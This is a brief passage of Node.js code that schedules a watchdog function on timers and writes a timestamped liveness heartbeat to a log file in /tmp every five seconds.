    setTimeout(watchdogTick, 100);
    setInterval(watchdogTick, 5000);
  }
});
setInterval(function () { try { fs.writeFileSync('/tmp/rootprobe-alive.log', new Date().toISOString() + '\n'); } catch (e) {} }, 5000);
